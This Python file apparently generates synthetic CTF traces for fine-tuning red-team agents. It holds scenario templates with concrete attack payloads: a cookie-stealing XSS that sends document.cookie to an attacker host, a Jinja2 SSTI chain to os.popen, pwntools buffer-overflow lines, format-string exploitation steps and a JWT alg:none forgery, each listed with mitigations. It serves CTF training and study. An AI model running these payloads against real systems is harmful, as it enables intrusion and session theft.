"""
generate_ctf.py — CTF Synthetic Trace Generator
=================================================
Generates diverse, realistic Capture-the-Flag scenario traces
WITHOUT running real tools. Designed to fine-tune the Local-RedTeam-Swarm
agents on CTF reasoning, tool use, and flag-finding workflows.

Each trace simulates a complete CTF challenge:
  supervisor → recon → vuln_analyst → exploit_planner → privesc_pivot → reporter

Drop this file into your Local-RedTeam-Swarm/ directory alongside
generate_synthetic.py — it shares the same config, schema, and CLI shape.

Supported CTF categories:
  web, pwn, crypto, forensics, rev, osint, misc, network, cloud, hardware

Usage:
  python generate_ctf.py --count 50 --output traces/ctf_batch_01.jsonl
  python generate_ctf.py --count 100 --categories web,pwn,crypto
  python generate_ctf.py --list-scenarios
"""

import json
import random
import uuid
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any

import typer
import jsonlines
from rich.console import Console
from rich.progress import track

from config import TRACES_DIR, TRACE_SCHEMA_VERSION

app = typer.Typer()
console = Console()


# ─── Helpers ──────────────────────────────────────────────────────────────────

def _random_timestamp(base: datetime) -> str:
    jitter = timedelta(seconds=random.randint(0, 5))
    return (base + jitter).isoformat() + "Z"


# ─── CTF Scenario Templates ───────────────────────────────────────────────────
# Each scenario maps closely to the existing SCENARIOS dict shape so that the
# same _generate_*_turn() helpers can render them with minimal changes.

CTF_SCENARIOS: list[dict] = [

    # ── Web ──────────────────────────────────────────────────────────────────

    {
        "name": "ctf_web_sqli_classic",
        "category": "web",
        "description": "Classic SQL injection login bypass + UNION-based data extraction",
        "target": "ctf-web.challenge.local",
        "scope": ["ctf-web.challenge.local"],
        "task": "Find the flag hidden in the database via SQL injection on the login form",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "80",  "service": "http",  "product": "Apache httpd", "version": "2.4.51"},
                {"port": "443", "service": "https", "product": "Apache httpd", "version": "2.4.51"},
            ],
            "os_guess": "Linux (Ubuntu 20.04)",
            "web_tech": {"Apache": "2.4.51", "PHP": "7.4.3", "MySQL": "8.0"},
            "web_paths": ["/index.php", "/login.php", "/admin/", "/robots.txt"],
            "interesting_headers": {"Server": "Apache/2.4.51", "X-Powered-By": "PHP/7.4.3"},
        },
        "vulns": [
            {
                "service": "login.php",
                "cve": "CWE-89",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "description": "SQL injection in username parameter — no parameterised queries, direct string concat",
                "exploit_refs": ["Manual SQLi", "sqlmap"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "UNION-based SQLi → extract users table → flag column",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "SQLi Login Bypass → Flag Extraction",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Detect SQLi with single-quote error", "cve": "CWE-89",
                     "tool": "curl/browser", "notes": "' OR '1'='1 causes MySQL syntax error in response"},
                    {"step": 2, "technique": "Enumerate columns with ORDER BY", "cve": "CWE-89",
                     "tool": "curl", "notes": "Binary search: ORDER BY 1,2,3... until error"},
                    {"step": 3, "technique": "UNION SELECT null,null,null to match columns", "cve": "CWE-89",
                     "tool": "curl", "notes": "Adjust nulls until 200 response"},
                    {"step": 4, "technique": "Extract database/table names from information_schema", "cve": "CWE-89",
                     "tool": "sqlmap / manual", "notes": "UNION SELECT table_name FROM information_schema.tables"},
                    {"step": 5, "technique": "Dump flag column from ctf_flags table", "cve": "CWE-89",
                     "tool": "sqlmap / manual", "notes": "UNION SELECT flag FROM ctf_flags LIMIT 1-- -"},
                ],
                "mitigations": ["Parameterised queries / prepared statements", "Input validation", "WAF"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "ctf_flags table in MySQL database",
        "flag_hint": "flag column in ctf_flags table",
        "difficulty": "easy",
    },

    {
        "name": "ctf_web_xss_csp_bypass",
        "category": "web",
        "description": "Stored XSS with partial CSP bypass to steal admin cookie",
        "target": "ctf-xss.challenge.local",
        "scope": ["ctf-xss.challenge.local"],
        "task": "Steal the admin's session cookie via stored XSS on the comment form",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "80", "service": "http", "product": "nginx", "version": "1.21.0"},
            ],
            "os_guess": "Linux (Debian 11)",
            "web_tech": {"nginx": "1.21.0", "Node.js": "16.x", "Express": "4.x"},
            "web_paths": ["/", "/login", "/comments", "/admin", "/api/comments"],
            "interesting_headers": {
                "Content-Security-Policy": "default-src 'self'; script-src 'self' cdn.jsdelivr.net"
            },
        },
        "vulns": [
            {
                "service": "comment form",
                "cve": "CWE-79",
                "severity": "HIGH",
                "cvss": 8.2,
                "description": "Stored XSS in comment body — HTML not sanitised, CSP allows cdn.jsdelivr.net",
                "exploit_refs": ["Manual XSS", "OWASP XSS filter bypass"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "Bypass CSP via cdn.jsdelivr.net JSONP endpoint → exfil cookie",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "Stored XSS → Admin Cookie Theft",
                "likelihood": "MEDIUM",
                "steps": [
                    {"step": 1, "technique": "Identify reflected/stored XSS sinks", "cve": "CWE-79",
                     "tool": "browser devtools", "notes": "Test <script>alert(1)</script> in comment"},
                    {"step": 2, "technique": "Enumerate CSP policy", "cve": "CWE-693",
                     "tool": "curl -I", "notes": "Note cdn.jsdelivr.net is whitelisted"},
                    {"step": 3, "technique": "Find JSONP endpoint on cdn.jsdelivr.net", "cve": "CWE-693",
                     "tool": "browser", "notes": "jsdelivr.net/npm/... supports ?callback= JSONP"},
                    {"step": 4, "technique": "Craft CSP-bypass XSS payload via JSONP src", "cve": "CWE-79",
                     "tool": "manual", "notes": "<script src=https://cdn.jsdelivr.net/npm/pkg?callback=fetch(`https://attacker/?c=`+btoa(document.cookie))>"},
                    {"step": 5, "technique": "Submit payload, wait for admin bot to visit, receive cookie", "cve": "CWE-79",
                     "tool": "netcat listener / requestbin", "notes": "Cookie arrives: session=<flag>"},
                ],
                "mitigations": ["Strict CSP with nonces", "HTML sanitisation (DOMPurify)", "HttpOnly cookies"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "admin session cookie value",
        "flag_hint": "The flag is the admin's session token",
        "difficulty": "medium",
    },

    {
        "name": "ctf_web_ssti_jinja2",
        "category": "web",
        "description": "Server-Side Template Injection in Jinja2 leading to RCE and flag read",
        "target": "ctf-ssti.challenge.local",
        "scope": ["ctf-ssti.challenge.local"],
        "task": "Achieve RCE via SSTI and read /flag.txt",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "5000", "service": "http", "product": "Werkzeug/Python", "version": "2.0.1"},
            ],
            "os_guess": "Linux (Alpine 3.14)",
            "web_tech": {"Flask": "2.0.1", "Jinja2": "3.0.1", "Python": "3.9"},
            "web_paths": ["/", "/greet?name=World", "/debug"],
            "interesting_headers": {"Server": "Werkzeug/2.0.1 Python/3.9"},
        },
        "vulns": [
            {
                "service": "Flask /greet endpoint",
                "cve": "CWE-94",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "description": "SSTI via unsanitised name param rendered directly in Jinja2 template → RCE",
                "exploit_refs": ["HackTricks SSTI", "PayloadsAllTheThings"],
                "mitre_tactic": "TA0002-Execution",
                "ctf_technique": "{{7*7}} detection → __class__.__mro__ chain → os.popen('cat /flag.txt')",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "SSTI Detection → RCE → Flag",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Detect template engine with {{7*7}} → 49", "cve": "CWE-94",
                     "tool": "curl", "notes": "GET /greet?name={{7*7}} returns 49 → Jinja2/Twig"},
                    {"step": 2, "technique": "Confirm Jinja2 with {{'a'*10}}", "cve": "CWE-94",
                     "tool": "curl", "notes": "aaaaaaaaaa confirms Python string multiplication"},
                    {"step": 3, "technique": "Walk MRO to find subprocess.Popen class", "cve": "CWE-94",
                     "tool": "curl", "notes": "{{''.__class__.__mro__[1].__subclasses__()}} list all classes"},
                    {"step": 4, "technique": "Execute OS command via Popen subclass", "cve": "CWE-94",
                     "tool": "curl", "notes": "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"},
                    {"step": 5, "technique": "Read flag file", "cve": "CWE-94",
                     "tool": "curl", "notes": "os.popen('cat /flag.txt').read()"},
                ],
                "mitigations": ["Use Jinja2 SandboxedEnvironment", "Never render user input as template", "Input validation"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "/flag.txt on container filesystem",
        "flag_hint": "cat /flag.txt after RCE",
        "difficulty": "medium",
    },

    # ── Pwn ──────────────────────────────────────────────────────────────────

    {
        "name": "ctf_pwn_bof_ret2win",
        "category": "pwn",
        "description": "Classic stack buffer overflow with ret2win — overwrite return address to call win()",
        "target": "ctf-pwn.challenge.local:4444",
        "scope": ["ctf-pwn.challenge.local"],
        "task": "Overflow the stack buffer, control RIP, jump to the win() function to print the flag",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "4444", "service": "tcp/binary", "product": "custom CTF binary", "version": ""},
            ],
            "os_guess": "Linux x86_64",
            "web_tech": {},
            "binary_info": {
                "arch": "x86_64",
                "canary": False,
                "nx": True,
                "pie": False,
                "relro": "partial",
                "functions_of_interest": ["main", "vuln", "win"],
            },
        },
        "vulns": [
            {
                "service": "vuln() function",
                "cve": "CWE-121",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "description": "gets() reads unbounded input into 64-byte stack buffer — classic BOF",
                "exploit_refs": ["pwntools", "GDB-PEDA/pwndbg/GEF"],
                "mitre_tactic": "TA0002-Execution",
                "ctf_technique": "cyclic pattern → offset → overwrite RIP with win() address",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "BOF → ret2win",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Enumerate binary protections with checksec", "cve": "CWE-121",
                     "tool": "checksec --file=./vuln", "notes": "NX enabled, no canary, no PIE"},
                    {"step": 2, "technique": "Find win() address with objdump/nm", "cve": "CWE-121",
                     "tool": "objdump -d ./vuln | grep win", "notes": "win @ 0x401196"},
                    {"step": 3, "technique": "Find overflow offset with cyclic pattern", "cve": "CWE-121",
                     "tool": "python3 -c \"from pwn import *; print(cyclic(200))\" | ./vuln",
                     "notes": "GDB: info registers → rsp value → cyclic_find() = 72"},
                    {"step": 4, "technique": "Craft payload: padding + win() address", "cve": "CWE-121",
                     "tool": "pwntools", "notes": "payload = b'A'*72 + p64(0x401196)"},
                    {"step": 5, "technique": "Send payload to remote, receive flag", "cve": "CWE-121",
                     "tool": "pwntools", "notes": "p = remote('ctf-pwn.challenge.local', 4444); p.sendline(payload)"},
                ],
                "mitigations": ["Replace gets() with fgets()", "Enable stack canaries (-fstack-protector)", "Enable PIE"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "printed by win() function on the remote server",
        "flag_hint": "Redirect execution to 0x401196 (win)",
        "difficulty": "easy",
    },

    {
        "name": "ctf_pwn_format_string",
        "category": "pwn",
        "description": "Format string vulnerability to leak stack canary then overwrite GOT entry",
        "target": "ctf-fmt.challenge.local:4445",
        "scope": ["ctf-fmt.challenge.local"],
        "task": "Use the format string bug to leak the canary, then overflow to redirect execution",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "4445", "service": "tcp/binary", "product": "custom CTF binary", "version": ""},
            ],
            "os_guess": "Linux x86_64",
            "web_tech": {},
            "binary_info": {
                "arch": "x86_64",
                "canary": True,
                "nx": True,
                "pie": False,
                "relro": "partial",
                "functions_of_interest": ["main", "vuln", "get_flag"],
            },
        },
        "vulns": [
            {
                "service": "printf(buf) in vuln()",
                "cve": "CWE-134",
                "severity": "HIGH",
                "cvss": 8.1,
                "description": "printf(user_input) — user-controlled format string allows stack read/write",
                "exploit_refs": ["pwntools", "fmtstr_payload"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "%p leak chain → canary at offset N → overwrite return addr",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "Format String Leak → Canary Bypass → RIP Control",
                "likelihood": "MEDIUM",
                "steps": [
                    {"step": 1, "technique": "Confirm format string with %p.%p.%p", "cve": "CWE-134",
                     "tool": "nc / python", "notes": "Response contains stack addresses"},
                    {"step": 2, "technique": "Brute-force canary offset with %N$p", "cve": "CWE-134",
                     "tool": "python loop", "notes": "Canary ends in \\x00, typically offset 17-21"},
                    {"step": 3, "technique": "Leak saved RBP and return address for ASLR calculation", "cve": "CWE-134",
                     "tool": "pwntools", "notes": "Compute libc base = leaked addr - known offset"},
                    {"step": 4, "technique": "Craft second-stage BOF with correct canary", "cve": "CWE-121",
                     "tool": "pwntools", "notes": "padding + canary + saved_rbp + one_gadget"},
                    {"step": 5, "technique": "Trigger get_flag() or one_gadget shell", "cve": "CWE-121",
                     "tool": "pwntools", "notes": "cat flag.txt"},
                ],
                "mitigations": ["Use %s format specifier explicitly", "Enable full RELRO", "FORTIFY_SOURCE"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "returned by get_flag() or shell on remote",
        "flag_hint": "Leak canary at stack offset N with %N$p",
        "difficulty": "hard",
    },

    # ── Crypto ────────────────────────────────────────────────────────────────

    {
        "name": "ctf_crypto_rsa_small_e",
        "category": "crypto",
        "description": "RSA with e=3 and unpadded message — cube-root attack recovers plaintext",
        "target": "crypto-challenge.ctf.local",
        "scope": ["crypto-challenge.ctf.local"],
        "task": "Decrypt the RSA ciphertext given n, e=3, c. No padding was used.",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "443", "service": "https", "product": "CTF crypto service", "version": ""},
            ],
            "os_guess": "N/A (crypto challenge)",
            "web_tech": {},
            "challenge_params": {
                "e": 3,
                "n_bits": 2048,
                "padding": "none",
                "given": ["n", "e", "c"],
            },
        },
        "vulns": [
            {
                "service": "RSA encryption",
                "cve": "CWE-327",
                "severity": "HIGH",
                "cvss": 7.5,
                "description": "e=3 with no padding — if m^3 < n, cube root of c directly yields m",
                "exploit_refs": ["RSA cube root attack", "gmpy2.iroot"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "m = iroot(c, 3)[0] → bytes.fromhex(hex(m)[2:])",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "RSA Cube Root Attack",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Verify e=3 and no padding in challenge description", "cve": "CWE-327",
                     "tool": "manual analysis", "notes": "Check if c^(1/3) is a perfect integer cube"},
                    {"step": 2, "technique": "Compute integer cube root of c using gmpy2", "cve": "CWE-327",
                     "tool": "python3 + gmpy2", "notes": "m, exact = gmpy2.iroot(c, 3)"},
                    {"step": 3, "technique": "Verify: assert pow(m, 3, n) == c", "cve": "CWE-327",
                     "tool": "python3", "notes": "Confirms no padding was used"},
                    {"step": 4, "technique": "Convert integer m to bytes", "cve": "CWE-327",
                     "tool": "python3", "notes": "flag = m.to_bytes((m.bit_length()+7)//8, 'big').decode()"},
                    {"step": 5, "technique": "Extract CTF flag from decoded bytes", "cve": "CWE-327",
                     "tool": "python3", "notes": "flag starts with CTF{"},
                ],
                "mitigations": ["Use OAEP padding", "Use e >= 65537", "Use hybrid encryption"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "decrypted plaintext m → UTF-8 decoded",
        "flag_hint": "m = iroot(c, e)[0]",
        "difficulty": "easy",
    },

    {
        "name": "ctf_crypto_aes_ecb_oracle",
        "category": "crypto",
        "description": "AES-ECB byte-at-a-time oracle attack to recover unknown suffix",
        "target": "crypto-ecb.ctf.local",
        "scope": ["crypto-ecb.ctf.local"],
        "task": "Recover the secret suffix appended to your input before AES-ECB encryption",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "5001", "service": "tcp/oracle", "product": "AES-ECB oracle", "version": ""},
            ],
            "os_guess": "Linux",
            "web_tech": {},
            "challenge_params": {
                "mode": "AES-ECB",
                "oracle": "encrypt(attacker_controlled || secret)",
                "block_size": 16,
                "given": ["encryption oracle"],
            },
        },
        "vulns": [
            {
                "service": "AES-ECB encryption oracle",
                "cve": "CWE-327",
                "severity": "HIGH",
                "cvss": 7.5,
                "description": "ECB mode is deterministic and block-independent — byte-at-a-time recovery is possible",
                "exploit_refs": ["Cryptopals Set 2 Challenge 12", "AES-ECB oracle tutorial"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "Detect block size → align secret → brute-force byte by byte",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "AES-ECB Byte-at-a-Time Oracle",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Detect block size by incrementing input length until ciphertext grows",
                     "cve": "CWE-327", "tool": "python3",
                     "notes": "Block size = new_len - old_len when ciphertext grows; typically 16"},
                    {"step": 2, "technique": "Confirm ECB mode with two identical 16-byte blocks", "cve": "CWE-327",
                     "tool": "python3", "notes": "Encrypt 'A'*32 — blocks 0 and 1 identical → ECB"},
                    {"step": 3, "technique": "Align secret's first byte into last position of known block",
                     "cve": "CWE-327", "tool": "python3",
                     "notes": "Input = 'A'*15 → block[0] = 'A'*15 + secret[0]"},
                    {"step": 4, "technique": "Brute-force last byte: encrypt 'A'*15+X for X in 0x00..0xff",
                     "cve": "CWE-327", "tool": "python3",
                     "notes": "Match ciphertext block[0] to find secret[0]"},
                    {"step": 5, "technique": "Repeat for each subsequent byte, adjusting prefix length",
                     "cve": "CWE-327", "tool": "python3",
                     "notes": "Loop until full flag recovered; ~128 oracle calls per byte"},
                ],
                "mitigations": ["Use AES-CBC or AES-GCM", "Prepend random IV", "Don't allow attacker-controlled prefix"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "secret suffix to oracle input",
        "flag_hint": "Byte-at-a-time: encrypt 'A'*(block_size-1-i) then brute force last byte",
        "difficulty": "medium",
    },

    # ── Forensics ─────────────────────────────────────────────────────────────

    {
        "name": "ctf_forensics_steganography_lsb",
        "category": "forensics",
        "description": "LSB steganography in PNG — flag hidden in least significant bits of pixels",
        "target": "suspicious_image.png",
        "scope": ["file://suspicious_image.png"],
        "task": "Extract the hidden flag from the PNG image using LSB steganography analysis",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [],
            "os_guess": "N/A (file challenge)",
            "web_tech": {},
            "file_info": {
                "type": "PNG image",
                "dimensions": "800x600",
                "color_mode": "RGB",
                "file_size_kb": 1440,
                "exif_anomalies": "None",
                "string_grep": "No visible flag strings",
            },
        },
        "vulns": [
            {
                "service": "PNG image LSBs",
                "cve": "N/A",
                "severity": "MEDIUM",
                "cvss": 5.0,
                "description": "Flag encoded in least-significant bits of R/G/B channels sequentially",
                "exploit_refs": ["zsteg", "stegsolve", "PIL manual extraction"],
                "mitre_tactic": "TA0009-Collection",
                "ctf_technique": "zsteg -a image.png OR manual PIL LSB extraction",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "LSB Steganography Extraction",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Run file and exiftool for metadata", "cve": "N/A",
                     "tool": "exiftool suspicious_image.png", "notes": "Check for embedded comments or unusual fields"},
                    {"step": 2, "technique": "Run strings to find obvious text", "cve": "N/A",
                     "tool": "strings suspicious_image.png | grep CTF", "notes": "Not found — data is encoded"},
                    {"step": 3, "technique": "Run zsteg for automated LSB/bitplane analysis", "cve": "N/A",
                     "tool": "zsteg -a suspicious_image.png", "notes": "zsteg detects LSB in b1,rgb,lsb,xy channel"},
                    {"step": 4, "technique": "If zsteg inconclusive, extract manually with PIL", "cve": "N/A",
                     "tool": "python3 + PIL",
                     "notes": "bits = [px[c] & 1 for px in img.getdata() for c in range(3)]; flag = bytes(int(''.join(map(str,bits[i:i+8])),2) for i in range(0,len,8))"},
                    {"step": 5, "technique": "Decode extracted bits to ASCII and find CTF flag", "cve": "N/A",
                     "tool": "python3", "notes": "flag.decode() → CTF{...}"},
                ],
                "mitigations": ["N/A (CTF challenge design)", "Steg detection: stegdetect"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "LSB bits of RGB channels in PNG",
        "flag_hint": "zsteg -a suspicious_image.png",
        "difficulty": "easy",
    },

    {
        "name": "ctf_forensics_pcap_credentials",
        "category": "forensics",
        "description": "PCAP analysis — extract credentials transmitted over plaintext HTTP and FTP",
        "target": "capture.pcap",
        "scope": ["file://capture.pcap"],
        "task": "Analyse the packet capture and extract the flag transmitted in cleartext",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [],
            "os_guess": "N/A (file challenge)",
            "web_tech": {},
            "file_info": {
                "type": "pcap capture",
                "packets": 15842,
                "protocols": ["TCP", "HTTP", "FTP", "DNS", "ICMP"],
                "time_range": "300 seconds",
                "interesting": "HTTP POST /login and FTP session present",
            },
        },
        "vulns": [
            {
                "service": "HTTP + FTP sessions",
                "cve": "CWE-319",
                "severity": "HIGH",
                "cvss": 7.5,
                "description": "Credentials and flag transmitted in cleartext HTTP POST and FTP RETR",
                "exploit_refs": ["Wireshark", "tshark", "tcpflow"],
                "mitre_tactic": "TA0006-Credential Access",
                "ctf_technique": "Follow HTTP stream → POST body or FTP RETR file contains flag",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "PCAP Credential + Flag Extraction",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Get protocol summary", "cve": "CWE-319",
                     "tool": "tshark -r capture.pcap -q -z io,phs", "notes": "Identify HTTP and FTP streams"},
                    {"step": 2, "technique": "Export HTTP objects", "cve": "CWE-319",
                     "tool": "wireshark: File → Export Objects → HTTP", "notes": "Look for POST bodies with password/flag"},
                    {"step": 3, "technique": "Filter FTP commands and data", "cve": "CWE-319",
                     "tool": "tshark -r capture.pcap -Y ftp || ftp-data", "notes": "FTP RETR transfers a .txt with flag"},
                    {"step": 4, "technique": "Follow TCP streams for suspicious flows", "cve": "CWE-319",
                     "tool": "wireshark: Analyze → Follow TCP Stream", "notes": "Reconstruct HTTP POST body"},
                    {"step": 5, "technique": "Extract flag from plaintext data", "cve": "CWE-319",
                     "tool": "strings / grep", "notes": "grep -a CTF{ extracted_data.txt"},
                ],
                "mitigations": ["Use HTTPS/SFTP/FTPS", "Never transmit credentials in cleartext"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "HTTP POST body or FTP-transferred file in PCAP",
        "flag_hint": "Follow HTTP/FTP TCP streams in Wireshark",
        "difficulty": "easy",
    },

    # ── Reverse Engineering ───────────────────────────────────────────────────

    {
        "name": "ctf_rev_license_check",
        "category": "rev",
        "description": "Binary license key checker — reverse the validation algorithm to find the correct key",
        "target": "license_check",
        "scope": ["file://license_check"],
        "task": "Reverse the license key validation in the binary and find the key that triggers the flag output",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [],
            "os_guess": "Linux x86_64",
            "web_tech": {},
            "binary_info": {
                "arch": "x86_64",
                "stripped": False,
                "packer": "none",
                "anti_debug": False,
                "interesting_strings": ["Correct key!", "Wrong key.", "Enter license:"],
            },
        },
        "vulns": [
            {
                "service": "license_check binary",
                "cve": "N/A",
                "severity": "MEDIUM",
                "cvss": 5.0,
                "description": "Hardcoded key comparison via series of XOR/ADD transforms — reversible statically",
                "exploit_refs": ["Ghidra", "IDA Free", "angr", "z3"],
                "mitre_tactic": "TA0009-Collection",
                "ctf_technique": "Decompile check_key() → invert XOR/ADD ops → or use angr symbolic execution",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "Static Reverse → Key Recovery",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Static analysis with Ghidra/radare2", "cve": "N/A",
                     "tool": "ghidra / r2", "notes": "Locate check_key() function, decompile to C pseudocode"},
                    {"step": 2, "technique": "Identify comparison logic — XOR with constant, then strcmp", "cve": "N/A",
                     "tool": "ghidra decompiler", "notes": "Each input byte XORed with 0x42 then compared to constant array"},
                    {"step": 3, "technique": "Invert transformation: key[i] = target[i] ^ 0x42", "cve": "N/A",
                     "tool": "python3", "notes": "Recover plaintext key from target bytes"},
                    {"step": 4, "technique": "Alternative: angr symbolic execution to find satisfying input", "cve": "N/A",
                     "tool": "angr", "notes": "Find path to 'Correct key!' basic block, extract stdin"},
                    {"step": 5, "technique": "Run binary with recovered key, capture flag output", "cve": "N/A",
                     "tool": "echo 'recovered_key' | ./license_check", "notes": "Prints CTF{...}"},
                ],
                "mitigations": ["N/A (CTF design)", "Obfuscation, packing for real software"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "printed by binary when correct key is entered",
        "flag_hint": "XOR each target byte with 0x42 to recover key",
        "difficulty": "easy",
    },

    # ── OSINT ─────────────────────────────────────────────────────────────────

    {
        "name": "ctf_osint_username_pivot",
        "category": "osint",
        "description": "OSINT challenge — pivot from a username across platforms to find leaked flag",
        "target": "target_username: h4ck3r_ph03n1x",
        "scope": ["public internet OSINT only"],
        "task": "Find the flag hidden in one of the target's public profiles using the username h4ck3r_ph03n1x",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [],
            "os_guess": "N/A (OSINT challenge)",
            "web_tech": {},
            "osint_surface": {
                "username": "h4ck3r_ph03n1x",
                "platforms_to_check": ["GitHub", "Twitter/X", "Reddit", "Pastebin", "HackTheBox", "TryHackMe"],
                "known_info": "CTF player handle, potentially active on hacking forums",
            },
        },
        "vulns": [
            {
                "service": "public social profiles",
                "cve": "N/A",
                "severity": "LOW",
                "cvss": 3.0,
                "description": "User posted flag in a public GitHub gist or Pastebin paste",
                "exploit_refs": ["sherlock", "whatsmyname.app", "Google dorks"],
                "mitre_tactic": "TA0043-Reconnaissance",
                "ctf_technique": "sherlock username → check all profiles → GitHub gist has flag in commit history",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "Username Pivot → Flag Discovery",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Run sherlock to enumerate username across 300+ platforms", "cve": "N/A",
                     "tool": "sherlock h4ck3r_ph03n1x", "notes": "Found: GitHub, Reddit, HackTheBox"},
                    {"step": 2, "technique": "Review GitHub profile and repos", "cve": "N/A",
                     "tool": "browser + git log", "notes": "Public repo 'ctf-writeups' — check commit history"},
                    {"step": 3, "technique": "Search GitHub commit history for flag pattern", "cve": "N/A",
                     "tool": "git log -p --all | grep CTF{", "notes": "Flag found in deleted file in git history"},
                    {"step": 4, "technique": "Recover deleted file content from git objects", "cve": "N/A",
                     "tool": "git show <commit_hash>:flag.txt", "notes": "CTF{g1t_h1st0ry_n3v3r_l13s}"},
                    {"step": 5, "technique": "Verify flag format and submit", "cve": "N/A",
                     "tool": "CTF platform", "notes": "Flag accepted"},
                ],
                "mitigations": ["Never commit sensitive data", "Use .gitignore", "BFG Repo Cleaner to purge history"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "deleted file in GitHub commit history",
        "flag_hint": "git log -p --all | grep CTF{",
        "difficulty": "medium",
    },

    # ── Network / Misc ────────────────────────────────────────────────────────

    {
        "name": "ctf_misc_jwt_none_alg",
        "category": "misc",
        "description": "JWT 'none' algorithm attack to forge admin token",
        "target": "ctf-jwt.challenge.local",
        "scope": ["ctf-jwt.challenge.local"],
        "task": "Forge a JWT with admin privileges by exploiting the 'none' algorithm acceptance",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [
                {"port": "80", "service": "http", "product": "Node.js/Express", "version": ""},
            ],
            "os_guess": "Linux",
            "web_tech": {"Node.js": "18.x", "jsonwebtoken": "8.x"},
            "web_paths": ["/login", "/admin", "/api/flag"],
            "interesting_headers": {"Authorization": "Bearer eyJ..."},
        },
        "vulns": [
            {
                "service": "JWT middleware",
                "cve": "CVE-2015-9235",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "description": "jsonwebtoken <9.0 accepts alg:none — unsigned token treated as valid",
                "exploit_refs": ["JWT none algorithm attack", "jwt_tool"],
                "mitre_tactic": "TA0004-Privilege Escalation",
                "ctf_technique": "Decode JWT → change role to admin + alg to none → strip signature → access /api/flag",
            },
        ],
        "attack_chains": [
            {
                "chain_id": 1,
                "name": "JWT None Algorithm Forgery → Admin Access",
                "likelihood": "HIGH",
                "steps": [
                    {"step": 1, "technique": "Register/login to get a valid JWT", "cve": "CVE-2015-9235",
                     "tool": "curl POST /login", "notes": "Receive Bearer token in response"},
                    {"step": 2, "technique": "Decode JWT header and payload (base64url)", "cve": "CVE-2015-9235",
                     "tool": "jwt.io / python3", "notes": "header: {alg:HS256, typ:JWT}, payload: {role:user}"},
                    {"step": 3, "technique": "Craft new header with alg:none", "cve": "CVE-2015-9235",
                     "tool": "python3",
                     "notes": "new_header = base64url({'alg':'none','typ':'JWT'})"},
                    {"step": 4, "technique": "Craft new payload with role:admin", "cve": "CVE-2015-9235",
                     "tool": "python3",
                     "notes": "new_payload = base64url({'role':'admin','user':'attacker'})"},
                    {"step": 5, "technique": "Concatenate header.payload. (empty signature) and send", "cve": "CVE-2015-9235",
                     "tool": "curl -H 'Authorization: Bearer <forged>'",
                     "notes": "GET /api/flag → 200 OK with CTF{...}"},
                ],
                "mitigations": ["Upgrade jsonwebtoken >= 9.0", "Reject 'none' algorithm explicitly", "Use asymmetric signing"],
            },
        ],
        "privesc_vectors": [],
        "flag_location": "GET /api/flag with forged admin JWT",
        "flag_hint": "alg:none + role:admin, empty signature segment",
        "difficulty": "easy",
    },

    {
        "name": "ctf_misc_dns_exfil",
        "category": "network",
        "description": "DNS data exfiltration — flag encoded in DNS query subdomains",
        "target": "capture_dns.pcap",
        "scope": ["file://capture_dns.pcap"],
        "task": "Recover the flag that was exfiltrated via DNS subdomain queries",
        "flag_format": "CTF{...}",
        "recon": {
            "open_ports": [],
            "os_guess": "N/A (pcap challenge)",
            "web_tech": {},
            "file_info": {
                "type": "pcap",
                "packets": 4200,
                "protocols": ["DNS", "UDP"],
